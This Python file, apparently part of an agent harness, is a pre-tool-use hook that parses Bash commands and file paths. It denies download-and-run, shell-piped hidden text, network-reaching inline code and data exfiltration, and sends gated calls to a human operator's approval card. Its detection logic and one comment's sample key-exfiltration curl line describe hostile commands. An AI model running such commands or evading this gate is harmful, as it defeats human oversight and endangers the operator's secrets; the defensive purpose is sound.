                        j += 1
                    if not cflag and j < min(ends[k], k + 10):
                        run = True
            elif pb == "stdin" and tok == "/dev/stdin":
                j, _ = _prog_before(tokens, ends, k)
                if j is not None and (_base(tokens[j]).lower() in _STDIN_READERS
                                      or _PY_PROG.match(_base(tokens[j]).lower())):
                    fed_shell = True
            elif pb == "node" and _inline_flag(tokens, k, ends[k], _is_node):
                inline = True
            elif pb == "perl" and _inline_flag(tokens, k, ends[k], _is_perl):
                inline = True
            elif (pb == "ruby" or pb == "osascript" or pb == "bun") and _inline_flag(tokens, k, ends[k], _is_e):
                inline = True
            elif pb == "php" and _inline_flag(tokens, k, ends[k], _is_r):
                inline = True
            elif pb == "deno" and tokens[k + 1:k + 2] == ["eval"]:
                inline = True
        elif pb[:1] == "p" and (pb in _PY_NAMES or _PY_PROG.match(pb)):
            py_pieces.add(ends[k])
            nxt = tokens[k + 1] if k + 1 < n else ""
            if nxt == "-" or (nxt[:1] == "-" and _inline_flag(tokens, k, ends[k], _is_py)):
                inline = True
    download = wget or bool(outs and any(_any_between(outs, k + 1, ends[k]) for k in curls))
    curl_write = bool(curls) and (_GITHUB_API_WRITE.search(command) is not None
                                  or bool(writes and any(_any_between(writes, k + 1, ends[k]) for k in curls)))
    wget_write = bool(posts and any(_any_between(posts, k + 1, ends[k]) for k in wgets))
    if not decode and dflags:
        decode = (any(_any_between(dflags, k + 1, ends[k]) for k in b64s)
                  or any(_any_between(dflags, k + 1, ends[k]) and any(t in _OPENSSL_B64 for t in tokens[k + 1:min(ends[k], k + 40)])
                         for k in openssls))
    if not decode and rflags:
        decode = any(_any_between(rflags, k + 1, ends[k]) for k in xxds)
    # --- openers: what a pipe, process/command substitution, variable, here-string or redirect feeds.
    # A script is non-literal (the token scan never saw it) when a shell's -c argument, eval's
    # argument or a shell's script file BEGINS with $( ` <( or $VAR; a $VAR or $( inside an
    # otherwise literal script (the helper's `until [ $(grep -c x f) -ge 14 ]` loops) is not.
    # Each kind stops looking once its flag is known, and an opener's neighbouring word is read
    # from the text, so word offsets are only built when an opener can still matter.
    script_sub = dl_fed = fed_interp = fetch_sub = tick_open = False
    starts: list[int] | None = None
    assigns: dict[str, list[tuple[int, bool]]] | None = None
    for m in _OPENER.finditer(cleaned):
        t = m.group()
        c = t[0]
        if c == "`":
            tick_open = not tick_open
            if not tick_open:
                continue
            t, c = "$(", "$"
        elif t == "||":
            continue
        if c == "|" or t == ">(":
            if fed_shell:
                continue
            chunk = cleaned[m.end():m.end() + 48].split(None, 1)
            q = next((p for p in _SPLIT.split(chunk[0]) if p), "") if chunk else ""
            if q and not _is_wrapper(q):  # the fed program itself: only a shell or an interpreter matters
                q = _base(q).lower()
                if q not in _SHELLS and q not in _INTERPS and not (q[:1] == "p" and _PY_PROG.match(q)):
                    continue
            if starts is None:
                starts = [x.start() for x in _WORD.finditer(cleaned)]  # aligned with tokens
            w = bisect_left(starts, m.end())  # the first word after the opener
            k = _program_after(tokens, w)
            if k is None:
                continue
            p = _base(tokens[k]).lower()
            if p in _SHELLS:
                fed_shell = True
            elif (p in _INTERPS or _PY_PROG.match(p)) and (ends[k] == k + 1 or tokens[k + 1] == "-"):
                fed_interp = inline = True  # | python3 and | python3 - read stdin; | python3 -c and -m do not
        elif c == ">" or c == "&":
            # curl … > x.sh saves a download (not 2>, >&2 or > /dev/null)
            if download or not fetch_pieces or cleaned[m.end():m.end() + 1] == "&":
                continue
            if starts is None:
                starts = [x.start() for x in _WORD.finditer(cleaned)]
            w = bisect_left(starts, m.end())
            if w == 0 or w >= n or ends[w - 1] != w or w not in fetch_pieces:
                continue
            s = m.start()
            if t != "&>" and s >= 1 and cleaned[s - 1] == "2" and (s == 1 or cleaned[s - 2] in " \t\n;&|("):
                continue
            if tokens[w] not in ("/dev/null", "-"):
                download = True
        elif t == "<<":
            if inline or not py_pieces:
                continue
            if starts is None:
                starts = [x.start() for x in _WORD.finditer(cleaned)]
            w = bisect_left(starts, m.end())
            if w > 0 and ends[w - 1] == w and w in py_pieces:
                inline = True  # python3 - <<'EOF' / python3 x.py <<EOF
        else:  # $( <( $ ${ <<< : only when directly after the program's flags
            w = -1
            if t == "$(" and fetch_pieces and not fetch_sub:
                if starts is None:
                    starts = [x.start() for x in _WORD.finditer(cleaned)]
                w = bisect_left(starts, m.end())
                if 0 < w < n and ends[w - 1] == w and w in fetch_pieces:
                    fetch_sub = True  # curl "https://x/?d=$(cat key)": a substitution inside curl's own arguments
            var = c == "$" and t != "$("
            if (script_sub if var else fed_shell if t == "<<<" else dl_fed):
                continue
            s = m.start()
            seg = cleaned[max(0, s - 48):s].rsplit(None, 1)  # the word before the opener, from the text
            prev = seg[-1] if seg else ""
            if not prev.isalnum():
                prev = _SPLIT.split(prev)[-1]
            if not prev or not _script_prog(prev):
                continue
            if w < 0:
                if starts is None:
                    starts = [x.start() for x in _WORD.finditer(cleaned)]
                w = bisect_left(starts, m.end())
            if w == 0 or (var and w >= n) or cleaned[starts[w - 1] + len(tokens[w - 1]):s].strip():
                continue  # a separator between: not this program's argument
            j, cflag = _prog_before(tokens, ends, w)
            if j is None:
                continue
            p = _base(tokens[j]).lower()
            if t == "<<<":
                if p in _SHELLS or p in ("source", "eval", "."):
                    fed_shell = True
                continue
            if t == "<(":
                ok = p in _SHELLS or p in _INTERPS or p in ("source", ".") or _PY_PROG.match(p) is not None
            else:
                ok = (p in _SHELLS and cflag) or p == "eval"
            if not ok:
                continue
            if var and starts[w] == m.end() and (name := _NAME.match(tokens[w])):
                if assigns is None:  # name -> offsets of its assignments and whether each is literal
                    assigns = {}
                    for a in _ASSIGNMENT.finditer(command):
                        assigns.setdefault(a.group(1), []).append(
                            (a.start(1), _LITERAL_VALUE.match(command, a.end()) is not None))
                seen = assigns.get(name.group(0), [])
                last = bisect_left(seen, (s, False)) - 1
                if last >= 0 and seen[last][1]:
                    continue  # its value is a literal set earlier in this command, scanned already
            script_sub = True
            if not var:
                k = _program_after(tokens, w)
                if k is not None and _base(tokens[k]).lower() in ("curl", "wget"):
                    dl_fed = True
    # --- G1..G4 in that order, first hit wins
    if (_CURL_WGET.search(command) and (fed_shell or fed_interp)) or dl_fed or (download and run):
        return "downloads code and runs it"
    if fed_shell or decode or script_sub:
        return "decodes or pipes hidden text into a shell"
    if inline and (_NET_OTHER.search(command) or (_NET_HTTP.search(command) and (nonlocal_host or not has_url))):
        return "inline code that reaches the network"
    if egress or _DEV_NET.search(command):
        return "sends data off this machine to another host"
    if (curl_write or wget_write) and (nonlocal_host or not has_url):
        return "sends data off this machine to another host"
    if fetch_sub and nonlocal_host:
        return "sends data off this machine to another host"  # GET exfil: a query built at runtime
    return None


def _path_reason(raw: str, cwd: Path) -> str | None:
    p = Path(raw).expanduser()
    p = (p if p.is_absolute() else Path(cwd) / p).resolve()
    if p.name in GATED_NAMES:
        return f"edits {p.name} (permissions, instructions or tools)"
    if p.parent == NAVIGATOR_CONTROL_DIR and _NAV_CONTROL_NAME.match(p.name):
        return f"writes {p.name} (which repos Navigator builds, its credits state)"
    if MEMORY_DIR.match(str(p)):
        return None
    if ".claude" in p.parts or ".git" in p.parts and "hooks" in p.parts:
        return "writes Claude or git configuration/hooks"
    for d in GATED_DIRS:
        if p == d or d in p.parents:
            return f"writes under {d}"
    return None


def gated_reason(tool_name: str, tool_input: dict, cwd: Path) -> str | None:
    """Why this tool call must stop for the operator, or None."""
    if tool_name == "Bash":
        return _bash_reason(str(tool_input.get("command", "")))
    key = WRITE_TOOLS.get(tool_name)
    if key and tool_input.get(key):
        return _path_reason(str(tool_input[key]), cwd)
    key = READ_TOOLS.get(tool_name)
    if key and tool_input.get(key):
        p = Path(str(tool_input[key])).expanduser()
        p = (p if p.is_absolute() else Path(cwd) / p).resolve()
        if p == CONDUCTOR_DIR or CONDUCTOR_DIR in p.parents:
            return "reads the chat service's approval state"
    return None


async def pre_tool_use_hook(input_data: dict, tool_use_id, context) -> dict:
    reason = gated_reason(input_data.get("tool_name", ""), input_data.get("tool_input") or {},
                          Path(input_data.get("cwd") or "/Users/Manoj/calwbot"))
    if reason is None:
        return {}
    return {"hookSpecificOutput": {"hookEventName": "PreToolUse", "permissionDecision": "deny",
                                   "permissionDecisionReason": f"{reason} — {APPROVAL_HINT}"}}


async def can_use_tool(tool_name: str, input_data: dict, context):
    from claude_agent_sdk import PermissionResultDeny
    return PermissionResultDeny(message="this needs a human OK and nobody can answer a prompt in this "
                                        "window; tell the operator what you wanted to run and why")


# no code or id here: the model must never hold what approves its own card
CARD_HINT = ("an approval card was sent to the operator (website, Telegram, terminal). Stop and wait; "
             "if it is approved a helper will run exactly the same command, in the same folder, and report back.")
TOO_LONG_HINT = ("too long to show the operator on an approval card; split it into shorter steps so the "
                 "gated part can be shown in full")


def make_hook(cards, on_card):
    """C3: a gated call raises an approval card instead of a plain deny; the one identical call
    after the operator approves it is allowed (explicitly, so no permission prompt can stop it)."""
    async def hook(input_data: dict, tool_use_id, context) -> dict:
        from navigator.conductor.cards import CardError, Declined
        name, tool_input = input_data.get("tool_name", ""), input_data.get("tool_input") or {}
        cwd = str(input_data.get("cwd") or "/Users/Manoj/calwbot")
        reason = gated_reason(name, tool_input, Path(cwd))
        if reason is None:
            return {}
        used = cards.consume(name, tool_input, cwd=cwd)
        if used is not None:
            on_card(used)
            return {"hookSpecificOutput": {"hookEventName": "PreToolUse", "permissionDecision": "allow",
                                           "permissionDecisionReason": f"approval card {used['code']} approved"}}
        try:
            card, new = cards.raise_card(name, tool_input, reason, cwd=cwd)
        except Declined as d:
            ago = f"{d.minutes_ago} min ago" if d.minutes_ago else "under a minute ago"
            hint = f"the operator declined this exact action {ago} — don't retry, ask in chat"
        except CardError:
            hint = TOO_LONG_HINT
        else:
            hint = CARD_HINT
            if new:
                on_card(card)
        return {"hookSpecificOutput": {"hookEventName": "PreToolUse", "permissionDecision": "deny",
                                       "permissionDecisionReason": f"{reason} — {hint}"}}
    return hook
